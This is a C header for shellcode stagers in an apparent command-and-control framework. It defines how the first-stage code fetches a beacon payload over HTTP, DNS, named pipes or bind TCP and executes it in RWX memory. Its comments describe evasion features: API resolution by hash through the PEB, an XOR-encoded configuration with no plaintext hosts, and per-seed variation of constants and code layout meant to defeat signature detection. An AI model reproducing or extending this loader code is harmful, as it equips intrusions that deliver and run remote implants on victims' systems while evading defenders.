/* stagers/stager.h - what every stager of ours shares.
 *
 * A stager is the first stage of a staged payload: a small piece of
 * position-independent code the launcher runs (CreateThread, a thread it
 * injects, a delegate PowerShell invokes). It fetches the beacon - "the
 * stage", the same bytes a stageless export is - and calls it. That is all
 * it does, and the contract on the other side is one line (udrl/
 * ReflectiveLoader.c, src/ReflectiveDll.cpp): the whole stage in ONE
 * VirtualAlloc allocation, then a normal call to its first byte. Nothing is
 * passed in. The loader finds its own image by walking down from its own
 * address inside the allocation, maps the beacon, and from DllMain the
 * beacon frees the allocation (reason 4, container_release) and never
 * returns. So nothing the stager still needs may live in that allocation,
 * and the stager's thread is spent once the call is made.
 *
 * The official 4.9.1 stagers were Metasploit shellcode (block_api behind
 * `fc e8 89 00 00 00 60 89 e5 31 d2 64` / `fc 48 83 e4 f0 e8 c8 00 00 00 41
 * 51`, ROR13 hashes) with the host, URI and headers patched into fixed
 * offsets as plain text. These are our own:
 *
 *   - built from core.c and one protocol file (http.c, dns.c, pipe.c,
 *     bind.c) by stagers/build.py, per architecture and per seed, to a plain
 *     COFF object; build.py takes the code out of it exactly as the team
 *     server takes the loader out of udrl/ReflectiveLoader.<arch>.o (the
 *     same COFF self-containment rules: only REL32 references inside the
 *     one code section, no static data, no string literals, no CRT), puts a
 *     short entry prologue in front (and, behind the call, the return that
 *     a thread's caller expects) and emits a raw blob (xor.c, the decoder
 *     &encode("xor") asks for, is built the same way on its own, without
 *     core.c);
 *   - the same discipline as the loader: APIs by hash, modules by the hash
 *     of their base name, nothing resolved by name;
 *   - no configuration inside the code. The team server appends a block
 *     after it and the stager finds the head by its two magics. A blob on
 *     disk carries no host, URI, user agent or pipe name in the clear. The
 *     block (stagers/config.py builds the same thing, for the self-test):
 *         u32 magic0, u32 magic1     the variant's pair
 *         u16 body_len, u16 version   (version is 1)
 *         u32 key                     fresh for every export
 *         u8  body[body_len]          record: u8 tag, u8 reserved (0), u16 length, u8 value[length];
 *                                     body byte i is XORed with key >> ((i & 3) * 8)
 *   - the stage is not sent with a decoder stub in front of it any more
 *     (xor.bin / xor64.bin). What comes after the profile's own preamble is
 *         u32 key, u32 length ^ key, u32 words...
 *     and the stager decodes it itself: encoders.XorEncoder on the team
 *     server, stg_go here. A word on the wire is the running key; the plain
 *     word is it XOR the key before it, which then becomes the new key.
 *     http, https, bind tcp and the pipe get it as it is; dns gets it
 *     spelled in base32, five bits to a TXT character (dns.c);
 *   - the stage buffer is 16 MB reserved and committed as the stage arrives,
 *     not 4 MB committed up front. The reserve is the allocation's base, so
 *     the beacon frees all of it as before.
 *
 * The per-seed constants (hash initial value, multiplier and rotation, the
 * two magics, the re-entry value, every API hash) and the per-seed shapes
 * (the hash step, the order of the struct's fields, and a few equivalent
 * ways of writing the same code, so that two seeds differ in more than
 * their constants) all come from hashes.h, which stagers/hashes.py writes;
 * STG_SEED and STG_PROTO_* come from the command line. */

#ifndef STG_STAGER_H
#define STG_STAGER_H

#include <intrin.h>

#if defined(_M_X64)
typedef unsigned long long STG_PTR;               /* pointer-sized unsigned */
#define STG_PEB()            ((STG_PTR)__readgsqword(0x60))
#define STG_PEB_LDR          0x18                 /* PEB->Ldr */
#define STG_LDR_INLOAD       0x10                 /* Ldr->InLoadOrderModuleList */
#define STG_LDR_DLLBASE      0x30                 /* entry->DllBase */
#define STG_LDR_BASENAME     0x60                 /* entry->BaseDllName.Buffer */
#define STG_EXPDIR           136                  /* export directory in the optional header */
#elif defined(_M_IX86)
typedef unsigned long STG_PTR;
#define STG_PEB()            ((STG_PTR)__readfsdword(0x30))
#define STG_PEB_LDR          0x0C
#define STG_LDR_INLOAD       0x0C
#define STG_LDR_DLLBASE      0x18
#define STG_LDR_BASENAME     0x30
#define STG_EXPDIR           120
#else
#error "stagers build for x64 or x86 only"
#endif

/* Where the code begins, the stager does not work out for itself: the
 * prologue build.py puts in front of it hands it over as the entry's one
 * argument (x64: lea rcx,[rip+n]; x86: call $+5 / pop / add / push). An
 * earlier version took its own address inside stg_entry - x64 with a
 * rip-relative reference, x86 by calling itself a second time and reading
 * the return address, as the loader does - and scanned ahead from there.
 * Two things were wrong with that: MSVC puts stg_entry at the very start
 * of the code, so "ahead of stg_entry" was the whole code and the scan's
 * bound (set when the entry sat in the middle) did not reach the head on
 * x64; and MSVC turned the x86 re-entry into a tail jump, and the way back
 * to the launcher after it was through a return address that was not one. */

/* The helpers with one caller (the hash, the configuration reader, the
 * commit) are plain static functions: the compiler inlines them or calls
 * them, as it finds smaller, and one it inlined everywhere it does not keep.
 * They were `static __forceinline` and MSVC /O1 inlined every call AND left
 * the six bodies in the object - 347 bytes a fifth of the stager, code
 * nothing calls (run 47738532005's listing). build.py is red on that now. */
#define STG_INLINE           static
/* outlined on purpose: called from many places, and a body inlined at
 * every one of them is what makes compiler-written shellcode large */
#define STG_NOINLINE         __declspec(noinline)

/* clang's _ReturnAddress is a call to a helper (an external symbol); the
 * intrinsic is __builtin_return_address. MSVC's _ReturnAddress is the
 * intrinsic itself. Nothing uses it now that the prologue hands over where
 * the code begins; it stays for a protocol file that needs an address of
 * its own. */
#if defined(__clang__)
#define STG_RETADDR()        ((STG_PTR)__builtin_return_address(0))
#else
#define STG_RETADDR()        ((STG_PTR)_ReturnAddress())
#endif

/* four characters as one immediate - the way a short name is written on the
 * stack without a string literal: STG_W4('w', 'i', 'n', 'i) is "wini". (The
 * numbers are never spelled by hand: a first version wrote 0x6E696E77 for
 * "wini", which is "wnin" in little-endian bytes, asked for "wninnet" and
 * found no module - and nothing but the self-test could have said so.) */
#define STG_W4(a, b, c, d) ((unsigned long)(unsigned char)(a) | ((unsigned long)(unsigned char)(b) << 8) | \
                            ((unsigned long)(unsigned char)(c) << 16) | ((unsigned long)(unsigned char)(d) << 24))

/* how far behind the first byte of the code the configuration head may
 * sit: more than build.py's wall (the code) and the zeros behind it, and
 * still inside the blob's first page (4096 - 31, the x64 prologue), so that
 * the scan never reads past an allocation the launcher made for the blob
 * alone - also when there is no head and it runs to the bound. build.py
 * checks both. */
#define STG_SCAN             0x0A00
/* the stage buffer */
#define STG_RESERVE          0x01000000UL
#define STG_CHUNK            0x00010000UL
#define STG_MEM_COMMIT       0x00001000UL
#define STG_MEM_RESERVE      0x00002000UL
#define STG_MEM_RELEASE      0x00008000UL
#define STG_PAGE_NOACCESS    0x00000001UL
#define STG_PAGE_RWX         0x00000040UL
#define STG_GRAN             0x00010000UL     /* what stg_commit commits in */

/* configuration records (tag, reserved 0, u16 length, value); strings end
 * with a NUL that is part of the length. What each protocol reads:
 *   http, https  port (the stager host's), skip, flags (HttpOpenRequestA's),
 *                mode, host, uri, ua, headers
 *   dns (x86)    skip (CHARACTERS of dns_stager_prepend), mode, extra
 *   pipe (x86)   mode, extra; the stager is the SERVER of that pipe
 *   bind tcp     port, mode, bindhost, garbage; the stager LISTENS
 * A record of a protocol this stager does not read is passed over. */
#define STG_T_PORT           1     /* u16, host order: the listener's port (bind tcp), the stager host's (http) */
#define STG_T_SKIP           2     /* u16: the profile's preamble in front of the stage - bytes (http), characters (dns) */
#define STG_T_FLAGS          3     /* u32, the protocol's own flags (http: HttpOpenRequestA's) */
#define STG_T_MODE           4     /* u32 */
#define STG_T_BINDHOST       5     /* u32, network order (bind tcp: 127.0.0.1 as 0x0100007F) */
#define STG_T_GARBAGE        6     /* u32, bytes in front of the stage (bind tcp: .bind_tcp_garbage) */
#define STG_T_HOST           7     /* string */
#define STG_T_URI            8     /* string */
#define STG_T_UA             9     /* string */
#define STG_T_HEADERS        10    /* string */
#define STG_T_EXTRA          11    /* string: the pipe's full name (\\.\pipe\<name>); the DNS suffix behind the
                                    * counter (.stage.<id>.<domain>, or <subhost>.<domain>), as the team
                                    * server writes it - its leading dot included where it has one */

/* STG_T_MODE */
#define STG_M_DECODE         0     /* [key][length ^ key][words]: decode, then call */
#define STG_M_RAW            1     /* another party's stage (a foreign listener): call
                                     * what was received, it carries its own decoder */

/* what the thread ends with when something went wrong: the number comes
 * back from stg_entry, and the prologue returns with it. A thread that ends
 * with anything but 0 is a stager that did not get to its stage, and the
 * number says where. */
#define STG_E_CONFIG         0xE001 /* no configuration head behind us */
#define STG_E_KERNEL32       0xE002 /* kernel32.dll not in the module list */
#define STG_E_K32API         0xE003 /* a kernel32 function was not found */
#define STG_E_MODULE         0xE010 /* the protocol's module did not load */
#define STG_E_API            0xE011 /* a function of it was not found */
#define STG_E_ALLOC          0xE020 /* the stage buffer */
#define STG_E_IO             0xE030 /* + step: the protocol's own calls */
#define STG_E_SHORT          0xE040 /* fewer bytes than the preamble asks for */
#define STG_E_STAGE          0xE041 /* the stage header does not describe what arrived */
#define STG_E_RETURN         0xE051 /* the stage returned - it never does */

/* the stage's first byte, called with nothing. A beacon never returns from
 * it; cdecl so that whatever comes back (the self-test's stage) leaves the
 * stack as a plain ret would. */
typedef unsigned long (__cdecl *STG_STAGE)(void *);
typedef void * (__stdcall *STG_VALLOC)(void *, STG_PTR, unsigned long, unsigned long);
typedef int   (__stdcall *STG_VFREE)(void *, STG_PTR, unsigned long);
typedef void * (__stdcall *STG_LOADLIBA)(const char *);

/* The struct's fields, in four groups. What a seed puts in which order is
 * STG_BODY in hashes.h: the order is one of the shapes a seed picks, and it
 * is the one that changes the most bytes (every instruction that reaches
 * into the struct carries a displacement).
 *
 * The strings are decoded INTO the struct, never where they lie in the head.
 * A launcher may run the stager from memory it cannot write: the Windows
 * Executable stubs make the payload PAGE_EXECUTE_READ before its thread
 * starts (a staged exe with a stager of ours in it died in the decode loop
 * on a write into its own blob, 2026-12-07 - under a debugger, after every
 * other form had passed). So nothing in the blob is written to, ever, and
 * the self-test runs every blob from read-only executable memory.
 *
 * What a string may be long: STG_L_STR bytes, its NUL included, for each of
 * the five. A record past that is refused (STG_E_CONFIG); the team server
 * refuses it first, with the reason (StagerConfig.set). The five buffers are
 * the same length and lie in the record tags' order, which is what lets the
 * C decode them through one call (core.c): a chain five ways over the tag is
 * what the compiler turned into a jump table in .rdata.
 *
 * The buffers are one block behind the groups, always last, whatever order
 * a seed puts the groups in: inside a group they pushed every field behind
 * them past the 127 an instruction can reach with a byte, and each access
 * to one grew by three or four bytes. */
#define STG_L_STR             512
#define STG_O_HOST            (0 * STG_L_STR)
#define STG_O_URI             (1 * STG_L_STR)
#define STG_O_UA              (2 * STG_L_STR)
#define STG_O_HEADERS         (3 * STG_L_STR)
#define STG_O_EXTRA           (4 * STG_L_STR)
#define STG_F_CFG   unsigned long num[6];     /* port, skip, flags, mode, bind host, garbage */
#define STG_F_KERN  STG_PTR kern; STG_LOADLIBA LoadLibraryA;
#define STG_F_API   STG_VALLOC VirtualAlloc; STG_VFREE VirtualFree;
#define STG_F_BUF   unsigned char * base; unsigned long fill;

#include "hashes.h"           /* the seed's constants and shapes: STG_BODY, STG_S_* */
struct stg {
    STG_BODY
    char text[5 * STG_L_STR];      /* host, uri, user agent, headers, extra: STG_O_* */
};

/* num[i] holds record tag i + 1: the numbers all lie as 32 bits, the two
 * that travel as 16 (port, skip) zero-extended by the reader. (The macros
 * are member expressions, for `s->stg_port`: anything that needs brackets
 * around it does not go in one - `s->(...)`. stg_port is cut to 16 bits
 * where it is passed as that, in the protocol file.) */
#define stg_port     num[0]
#define stg_skip     num[1]
#define stg_flags    num[2]
#define stg_mode     num[3]
#define stg_bindhost num[4]
#define stg_garbage  num[5]
/* the strings: s->text + STG_O_HOST, + STG_O_URI, ... */

/* what the fields are: num[0] port, num[1] skip, num[2] flags, num[3] mode,
 * num[4] bind host, num[5] garbage; text, the five strings in the record
 * tags' order - host, uri, user agent, headers, extra (the pipe name, the
 * DNS suffix) - NUL-terminated and empty when the head had none; the stage
 * buffer is [0, fill) in and writable up to one chunk beyond */

/* the entry: __cdecl (core.c says why) */
/* the entry: __cdecl, one argument - where the code begins (the prologue's
 * doing, see above). Returns the thread's exit code; the stage, when it
 * comes, never returns to it. */
unsigned long __cdecl stg_entry(void * code);

/* the protocol file's part: put the stage into s->base (s->fill bytes) and
 * hand it to stg_go */
/* core.c defines, in this order, what a protocol file calls:
     stg_run     - the protocol file's own part: puts the stage into
                   s->base (s->fill bytes) and hands it to stg_go
     stg_go      - decodes the stage and calls its first byte
     stg_fail    - gives the buffer back and returns the number (so: `return
                   stg_fail(s, STG_E_...)`)
     stg_commit  - makes the next chunk of the stage buffer writable
     stg_module, stg_export - the API lookup */
#endif
